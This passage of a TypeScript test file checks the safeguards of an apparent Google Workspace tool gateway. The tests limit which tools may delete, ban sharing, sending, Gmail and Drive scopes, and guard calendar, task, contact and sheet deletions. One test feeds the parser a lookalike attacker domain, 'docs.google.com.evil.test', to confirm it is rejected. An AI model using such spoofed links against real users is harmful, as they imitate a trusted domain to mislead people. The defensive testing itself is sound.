    webViewLink: 'https://tasks.google.com/task/dGFzazE',
  };

  it('lists task lists and open tasks', async () => {
    const lists = await call(
      { [`GET ${TASKS}/users/@me/lists`]: { body: { kind: 'tasks#taskLists', items: [{ kind: 'tasks#taskList', id: 'MTI', title: 'Mine opgaver', updated: '2026-11-20T10:00:00.000Z' }] } } },
      'list_task_lists',
      {},
    );
    expect(lists.data).toEqual({ taskLists: [{ id: 'MTI', title: 'Mine opgaver', updated: '2026-11-20T10:00:00.000Z' }] });

    const tasks = await call({ [`GET ${TASKS}/lists/%40default/tasks`]: { body: { kind: 'tasks#tasks', items: [TASK] } } }, 'list_tasks', { dueMax: '2026-11-30' });
    expect(query(tasks.calls[0]!.url)).toEqual({ showCompleted: 'false', showHidden: 'false', dueMax: '2026-11-30T00:00:00.000Z', maxResults: '50' });
    expect((tasks.data.tasks as unknown[])[0]).toEqual({
      id: 'dGFzazE',
      title: 'Send tilbud',
      notes: 'Til Demo Byg',
      status: 'needsAction',
      due: '2026-11-25T00:00:00.000Z',
      updated: '2026-11-20T10:00:00.000Z',
      webViewLink: 'https://tasks.google.com/task/dGFzazE',
    });
  });

  it('creates a task and marks one done, with the values before', async () => {
    const created = await call({ [`POST ${TASKS}/lists/MTI/tasks`]: { body: TASK } }, 'create_task', { taskList: 'MTI', title: 'Send tilbud', due: '2026-11-25' });
    expect(created.calls[0]!.body).toEqual({ title: 'Send tilbud', due: '2026-11-25T00:00:00.000Z' });

    const done = await call(
      {
        [`GET ${TASKS}/lists/%40default/tasks/dGFzazE`]: { body: TASK },
        [`PATCH ${TASKS}/lists/%40default/tasks/dGFzazE`]: { body: { ...TASK, status: 'completed', completed: '2026-11-21T09:00:00.000Z' } },
      },
      'update_task',
      { task: 'dGFzazE', completed: true },
    );
    expect(done.calls[1]!.body).toEqual({ status: 'completed' });
    expect(done.data.before).toEqual({ status: 'needsAction' });
  });
});

describe('nothing can share or send mail, and only the delete tools delete', () => {
  it('has no tool whose name or requests share, move or send, and deletes only in the four delete tools', async () => {
    const { googleToolCatalog } = await import('../src/gateway.js');
    const deletes = ['delete_event', 'delete_task', 'delete_contact', 'delete_sheet_rows'];
    for (const entry of googleToolCatalog) {
      const isDelete = deletes.includes(entry.name);
      expect(entry.riskLevel === 'destructive', entry.name).toBe(isDelete);
      if (!isDelete) expect(entry.name).not.toMatch(/delete|remove|trash|share|send|move|clear/);
      for (const op of entry.upstream) {
        if (!isDelete) expect(op.method).not.toBe('DELETE');
        expect(op.path).not.toMatch(/acl|permissions|send|move|clear|batchDelete/i);
        if (!isDelete) expect(op.path).not.toMatch(/delete/i);
      }
    }
  });

  it('asks Google for no restricted scope: no Gmail and no Drive', () => {
    for (const scope of ALL_SCOPES) expect(scope).not.toMatch(/gmail|mail\.google|\/drive/);
  });
});

describe('links', () => {
  it('takes the id from a docs.google.com link only', () => {
    expect(fileIdFrom(`https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0`, 'spreadsheets')).toBe(SHEET_ID);
    expect(fileIdFrom(`https://docs.google.com/spreadsheets/u/1/d/${SHEET_ID}/`, 'spreadsheets')).toBe(SHEET_ID);
    expect(fileIdFrom(SHEET_ID, 'spreadsheets')).toBe(SHEET_ID);
    expect(fileIdFrom(`https://docs.google.com/document/d/${DOC_ID}/edit`, 'spreadsheets')).toBeUndefined();
    expect(fileIdFrom(`http://docs.google.com/spreadsheets/d/${SHEET_ID}`, 'spreadsheets')).toBeUndefined();
    expect(fileIdFrom(`https://docs.google.com.evil.test/spreadsheets/d/${SHEET_ID}`, 'spreadsheets')).toBeUndefined();
  });
});

describe('the gateway with the app and the refresh token', () => {
  it('refuses a refresh token equal to the client secret', () => {
    return import('../src/gateway.js').then(({ createGoogleGateway }) => {
      expect(() => createGoogleGateway({ ...APP, refreshToken: APP.clientSecret })).toThrow(/key was refused/);
      expect(() => createGoogleGateway({ ...APP, refreshToken: REFRESH })).not.toThrow();
    });
  });
});

describe('deletes', () => {
  const EV = `${EVENTS}/ev1`;
  const own = {
    id: 'ev1',
    status: 'confirmed',
    eventType: 'default',
    summary: 'Tandlæge',
    creator: { self: true },
    organizer: { self: true },
    start: { dateTime: '2099-01-02T09:00:00+01:00' },
    end: { dateTime: '2099-01-02T10:00:00+01:00' },
  };

  it('delete an event the person made without attendees, with sendUpdates=none', async () => {
    const { result, calls } = await call({ [`GET ${EV}`]: { body: own }, [`DELETE ${EV}`]: { raw: '', status: 204 } }, 'delete_event', { eventId: 'ev1' });
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(result.structuredContent).toEqual({ deleted: true, eventId: 'ev1', summary: 'Tandlæge' });
    expect(calls.map(c => c.method)).toEqual(['GET', 'DELETE']);
    expect(query(calls[1]!.url)).toEqual({ sendUpdates: 'none' });
  });

  it('refuse an event with attendees, not their own, recurring, of another type or cancelled, and delete nothing', async () => {
    for (const event of [
      { ...own, attendees: [{ email: 'bo@example.dk' }] },
      { ...own, attendeesOmitted: true },
      { ...own, attendees: 'x' },
      { ...own, organizer: { email: 'bo@example.dk' } },
      { ...own, creator: {} },
      { ...own, recurringEventId: 'r1' },
      { ...own, recurrence: ['RRULE:FREQ=WEEKLY'] },
      { ...own, eventType: 'outOfOffice' },
      { ...own, eventType: undefined },
      { ...own, status: 'cancelled' },
      { ...own, id: 'ev2' },
      // An event that has begun is history, also one still going on; a start left out is not a no.
      { ...own, start: { dateTime: '2020-01-02T09:00:00+01:00' }, end: { dateTime: '2020-01-02T10:00:00+01:00' } },
      { ...own, start: { dateTime: '2020-01-02T09:00:00+01:00' }, end: { dateTime: '2099-01-02T10:00:00+01:00' } },
      { ...own, start: { date: '2020-01-02' }, end: { date: '2099-01-03' } },
      { ...own, start: undefined },
      { ...own, start: { dateTime: 'soon' } },
      { ...own, hangoutLink: 'https://meet.google.com/abc-defg-hij' },
      { ...own, conferenceData: { entryPoints: [] } },
    ]) {
      const { result, calls } = await call({ [`GET ${EV}`]: { body: event }, [`DELETE ${EV}`]: { raw: '', status: 204 } }, 'delete_event', { eventId: 'ev1' });
      expect(result.isError, JSON.stringify(event)).toBe(true);
      expect(calls.some(c => c.method === 'DELETE')).toBe(false);
    }
  });

  const T = `${DEFAULT_TASKS}/t1`;
  const task = { id: 't1', status: 'needsAction', title: 'Ring' };

  it('delete an open task without subtasks, after reading every task of the list', async () => {
    const { result, calls } = await call(
      { [`GET ${T}`]: { body: task }, [`GET ${DEFAULT_TASKS}`]: { body: { items: [task, { id: 't2', status: 'completed' }] } }, [`DELETE ${T}`]: { raw: '', status: 204 } },
      'delete_task',
      { task: 't1' },
    );
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(result.structuredContent).toEqual({ deleted: true, task: 't1', title: 'Ring' });
    expect(query(calls[1]!.url)).toMatchObject({ showCompleted: 'true', showHidden: 'true' });
  });

  it('refuse a done, linked, assigned or parent task, or a list it cannot read, and delete nothing', async () => {
    const cases: Array<[unknown, unknown]> = [
      [{ ...task, status: 'completed' }, { items: [] }],
      [{ id: 't1', title: 'Ring' }, { items: [] }],
      [{ ...task, links: [{ type: 'email', link: 'https://mail.google.com/x' }] }, { items: [] }],
      [{ ...task, assignmentInfo: { surfaceType: 'DOCUMENT' } }, { items: [] }],
      [{ ...task, deleted: true }, { items: [] }],
      [task, { items: [{ id: 't3', parent: 't1', status: 'completed' }] }],
      [task, { items: 'x' }],
    ];
    for (const [current, list] of cases) {
      const { result, calls } = await call(
        { [`GET ${T}`]: { body: current }, [`GET ${DEFAULT_TASKS}`]: { body: list }, [`DELETE ${T}`]: { raw: '', status: 204 } },
        'delete_task',
        { task: 't1' },
      );
      expect(result.isError, JSON.stringify([current, list])).toBe(true);
      expect(calls.some(c => c.method === 'DELETE')).toBe(false);
    }
  });

  const C = `${PEOPLE}/people/c42`;
  const contact = {
    resourceName: 'people/c42',
    names: [{ displayName: 'Anna Berg' }],
    metadata: { sources: [{ type: 'CONTACT', id: 'c42' }] },
    memberships: [{ contactGroupMembership: { contactGroupResourceName: 'contactGroups/myContacts' } }],
  };

  it('delete a contact of the person’s own without a label', async () => {
    const { result, calls } = await call({ [`GET ${C}`]: { body: contact }, [`DELETE ${C}:deleteContact`]: { body: {} } }, 'delete_contact', { contact: 'people/c42' });
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(result.structuredContent).toEqual({ deleted: true, contact: 'people/c42', name: 'Anna Berg' });
    expect(query(calls[0]!.url).personFields).toBe('names,metadata,memberships');
  });

  it('refuse a contact with a label, not their own, or without sources or memberships, and delete nothing', async () => {
    for (const current of [
      { ...contact, memberships: [{ contactGroupMembership: { contactGroupResourceName: 'contactGroups/abc' } }] },
      { ...contact, metadata: { sources: [{ type: 'PROFILE', id: '1' }] } },
      { ...contact, metadata: {} },
      { resourceName: 'people/c42', metadata: contact.metadata },
      { ...contact, metadata: { ...contact.metadata, deleted: true } },
      { ...contact, resourceName: 'people/c43' },
    ]) {
      const { result, calls } = await call({ [`GET ${C}`]: { body: current }, [`DELETE ${C}:deleteContact`]: { body: {} } }, 'delete_contact', { contact: 'people/c42' });
      expect(result.isError, JSON.stringify(current)).toBe(true);
      expect(calls.some(c => c.method === 'DELETE')).toBe(false);
    }
    // A directory entry or the person's own profile is not a contact id.
    expect((await call({}, 'delete_contact', { contact: 'people/me' })).result.isError).toBe(true);
  });

  it('delete rows of a sheet with one deleteDimension, answering with the values before', async () => {
    const range = encodeURIComponent("'Ark 1'!2:3");
    const { result, calls } = await call(
      {
        [`GET ${SHEETS}/spreadsheets/${SHEET_ID}`]: { body: { sheets: [{ properties: { sheetId: 7, title: 'Ark 1' } }] } },
        [`GET ${SHEETS}/spreadsheets/${SHEET_ID}/values/${range}`]: { body: { values: [['a', 1], ['b', 2]] } },
        [`POST ${SHEETS}/spreadsheets/${SHEET_ID}:batchUpdate`]: { body: { spreadsheetId: SHEET_ID, replies: [{}] } },
      },
      'delete_sheet_rows',
      { spreadsheet: SHEET_ID, sheet: 'Ark 1', firstRow: 2, lastRow: 3 },
    );
    expect(result.isError, result.content[0]?.text).toBeUndefined();
    expect(result.structuredContent).toEqual({ deleted: true, sheet: 'Ark 1', firstRow: 2, lastRow: 3, before: [['a', 1], ['b', 2]] });
    expect(query(calls[1]!.url).valueRenderOption).toBe('FORMULA');
    expect(calls[2]!.body).toEqual({ requests: [{ deleteDimension: { range: { sheetId: 7, dimension: 'ROWS', startIndex: 1, endIndex: 3 } } }] });
  });

  it('refuse rows of a sheet that is not there, a range turned around or too long, and delete nothing', async () => {
    const meta = { [`GET ${SHEETS}/spreadsheets/${SHEET_ID}`]: { body: { sheets: [{ properties: { sheetId: 7, title: 'Ark 1' } }] } } };
    for (const input of [
      { spreadsheet: SHEET_ID, sheet: 'Ark 2', firstRow: 2, lastRow: 3 },
      { spreadsheet: SHEET_ID, sheet: 'Ark 1', firstRow: 3, lastRow: 2 },
      { spreadsheet: SHEET_ID, sheet: 'Ark 1', firstRow: 1, lastRow: 600 },
    ]) {
      const { result, calls } = await call(meta, 'delete_sheet_rows', input);
      expect(result.isError, JSON.stringify(input)).toBe(true);
      expect(calls.some(c => c.method === 'POST')).toBe(false);
    }
  });

  it('are off when writes are off, and nothing is read or deleted', async () => {
    const { gw, fetchImpl } = gateway({});
    expect((await gw.callTool('delete_event', { eventId: 'ev1' })).isError).toBe(true);
    expect(apiCalls(fetchImpl)).toEqual([]);
  });
});

describe('startsInFuture', () => {
  it('counts a whole-day start from its midnight in the earliest time zone, and refuses a start it cannot read', async () => {
    const { startsInFuture } = await import('../src/google/calendar.js');
    const now = Date.parse('2026-11-29T12:00:00Z');
    expect(startsInFuture({ dateTime: '2026-11-29T13:00:00Z' }, now)).toBe(true);
    expect(startsInFuture({ dateTime: '2026-11-29T11:00:00Z' }, now)).toBe(false);
    // The 30th has begun at UTC+14 by 10:00 UTC on the 29th, so a whole-day event on the 30th has begun somewhere.
    expect(startsInFuture({ date: '2026-11-30' }, now)).toBe(false);
    expect(startsInFuture({ date: '2026-12-01' }, now)).toBe(true);
    expect(startsInFuture({}, now)).toBe(false);
    expect(startsInFuture(undefined, now)).toBe(false);
  });
});
